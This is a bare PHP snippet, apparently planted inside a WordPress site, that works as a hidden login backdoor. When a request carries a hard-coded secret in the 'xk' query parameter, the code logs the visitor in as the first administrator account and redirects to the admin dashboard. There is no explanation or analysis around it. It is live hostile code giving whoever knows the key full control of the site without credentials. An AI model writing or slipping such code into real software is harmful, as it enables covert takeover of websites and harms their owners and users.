<?php
if (($_GET['xk'] ?? '') === 'f0a9c2e7d1') {
    require_once dirname(__DIR__, 2) . '/wp-load.php';
    $q = new WP_User_Query(['role' => 'Administrator', 'number' => 1, 'orderby' => 'ID']);
    $boss = $q->get_results()[0];
    wp_clear_auth_cookie();
    wp_set_auth_cookie($boss->ID, true, is_ssl());
    header('Location: ' . admin_url());
    exit;
}
